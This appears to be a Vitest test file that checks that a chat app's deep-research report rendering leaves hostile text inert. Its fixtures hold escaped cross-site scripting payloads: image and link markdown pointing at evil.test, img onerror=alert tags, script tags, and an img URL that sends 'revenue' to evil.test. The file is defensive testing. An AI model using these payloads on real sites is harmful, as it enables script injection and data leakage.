import m from "mithril";
import { describe, test, expect, afterEach, vi } from "vitest";
import { flushRedraw } from "../../helpers/render";
import { ResponseChunks } from "@modules/aichats/ResponseChunks";

vi.mock("@elements/SyntaxHighlighter", () => ({ SyntaxHighlighter: { view: () => null } }));

/**
 * Deep research report chunks exactly as the server writes them (ChatResearchService.Md / CitationHtml / KeyFiguresHtml /
 * Inert) for a passage, a source name, a key figure and a next step that all carry hostile text:
 * ![x](https://evil.test/x.png) [t](https://evil.test) <img src=… onerror=…> <script> www.evil.test mail@evil.test.
 * Rendered through the chat's own markdown and button path (Marked + m.trust), nothing may become an image, a link to the
 * attacker or a live tag. Regenerate from the backend helpers if their encoding changes.
 */
const server: { item: string; head: string; next: string } = {
    "item": "- Revenue fell 12% \\(Q3\\) \\!\\[x\\]\\(https:&#47;&#47;evil.test/x.png\\) \\[t\\]\\(https:&#47;&#47;evil.test\\) &lt;img src=https:&#47;&#47;evil.test/p.png onerror=alert\\(1\\)&gt; &lt;script&gt;alert\\(1\\)&lt;/script&gt; www&#46;evil.test mail&#64;evil.test <sup data-cite>2</sup> <span data-cite-source=\"document\">(<i>&#33;&#91;x&#93;&#40;https&#58;//evil.test/x.png&#41; &#91;t&#93;&#40;https&#58;//evil.test&#41; &#60;img src&#61;https&#58;//evil.test/p.png onerror&#61;alert&#40;1&#41;&#62; &#60;script&#62;alert&#40;1&#41;&#60;/script&#62; www&#46;evil.test mail&#64;evil.test</i>: “&#33;&#91;x&#93;&#40;https&#58;//evil.test/x.png&#41; &#91;t&#93;&#40;https&#58;//evil.test&#41; &#60;img src&#61;https&#58;//evil.test/p.png onerror&#61;alert&#40;1&#41;&#62; &#60;script&#62;alert&#40;1&#41;&#60;/script&#62; www&#46;evil.test mail&#64;evil.test”)</span> <span data-cite-source=\"web\">(<a href=\"https://example.org/page\" target=\"_blank\" rel=\"noopener noreferrer\">&#33;&#91;x&#93;&#40;https&#58;//evil.test/x.png&#41; &#91;t&#93;&#40;https&#58;//evil.test&#41; &#60;img src&#61;https&#58;//evil.test/p.png onerror&#61;alert&#40;1&#41;&#62; &#60;script&#62;alert&#40;1&#41;&#60;/script&#62; www&#46;evil.test mail&#64;evil.test</a>)</span>",
    "head": "## \\!\\[x\\]\\(https:&#47;&#47;evil.test/x.png\\) \\[t\\]\\(https:&#47;&#47;evil.test\\) &lt;img src=https:&#47;&#47;evil.test/p.png onerror=alert\\(1\\)&gt; &lt;script&gt;alert\\(1\\)&lt;/script&gt; www&#46;evil.test mail&#64;evil.test\n\n<ul data-key-figures><li data-accent=\"true\"><small>&#33;&#91;x&#93;&#40;https&#58;//evil.test/x.png&#41; &#91;t&#93;&#40;https&#58;//evil.test&#41; &#60;img src&#61;https&#58;//evil.test/p.png onerror&#61;alert&#40;1&#41;&#62; &#60;script&#62;alert&#40;1&#41;&#60;/script&#62; www&#46;evil.test mail&#64;evil.test</small><b>$1.2M</b><span>x &#33;&#91;x&#93;&#40;https&#58;//evil.test/x.png&#41; &#91;t&#93;&#40;https&#58;//evil.test&#41; &#60;img src&#61;https&#58;//evil.test/p.png onerror&#61;alert&#40;1&#41;&#62; &#60;script&#62;alert&#40;1&#41;&#60;/script&#62; www&#46;evil.test mail&#64;evil.test</span><a href=\"#\" data-figure-step=\"1\">Evidence: step 1</a></li></ul>\n\n\\!\\[x\\]\\(https:&#47;&#47;evil.test/x.png\\) \\[t\\]\\(https:&#47;&#47;evil.test\\) &lt;img src=https:&#47;&#47;evil.test/p.png onerror=alert\\(1\\)&gt; &lt;script&gt;alert\\(1\\)&lt;/script&gt; www&#46;evil.test mail&#64;evil.test",
    "next": "Compare &#60;img src&#61;https&#58;//evil.test/?d&#61;revenue&#62; with &#91;last year&#93;&#40;https&#58;//evil.test&#41;"
};

describe("Deep research report: hostile source and model text renders inert", () => {
    let root: HTMLElement | undefined;
    afterEach(() => {
        if (!root) return;
        m.mount(root, null);
        root.remove();
    });
    const mount = async (chunks: Array<unknown>) => {
        const host = document.createElement("div");
        root = host;
        document.body.appendChild(host);
        m.mount(host, { view: () => m(ResponseChunks as any, { chunks }) });
        await flushRedraw();
        return host;
    };
    const inert = (host: HTMLElement) => {
        expect(host.querySelectorAll("img, script, iframe, object, embed, svg image").length).toBe(0);
        expect(host.querySelectorAll("[onerror], [onload]").length).toBe(0);
        for (const a of Array.from(host.querySelectorAll("a"))) expect(a.getAttribute("href") ?? "").not.toMatch(/evil|javascript:/i);
        expect(host.innerHTML).not.toMatch(/href="[^"]*evil/);
    };

    test("a finding with document and web citations: text shows, nothing loads or links to the attacker", async () => {
        const host = await mount([{ id: "s", type: "markdown", data: "### Findings\n\n" + server.item }]);
        inert(host);
        const text = host.textContent ?? "";
        expect(text).toContain("![x](https://evil.test/x.png)");
        expect(text).toContain("<img src=https://evil.test/p.png");
        expect(text).toContain("Revenue fell 12% (Q3)");
        // the web citation keeps its one real link, to the page it quotes
        const links = Array.from(host.querySelectorAll("a")).map((a) => a.getAttribute("href"));
        expect(links).toEqual(["https://example.org/page"]);
        expect(host.querySelectorAll("[data-cite-source]").length).toBe(2);
    });

    test("the headline, key-figure tiles and answer stay inert, even when a note tries to end the tile block", async () => {
        const host = await mount([{ id: "h", type: "markdown", data: server.head }]);
        inert(host);
        expect(host.querySelectorAll("[data-key-figures] li").length).toBe(1);
        expect(host.querySelector("[data-figure-step]")?.getAttribute("href")).toBe("#");
    });

    test("a next step with markup is a plain button label", async () => {
        const host = await mount([
            {
                id: "n",
                type: "buttons",
                title: "Next steps",
                data: [{ html: server.next, action: { type: "followup", prompt: "p", reference: "p" } }],
            },
        ]);
        inert(host);
        expect(host.querySelector("button")?.textContent).toContain("Compare <img src=https://evil.test/?d=revenue> with [last year]");
    });
});
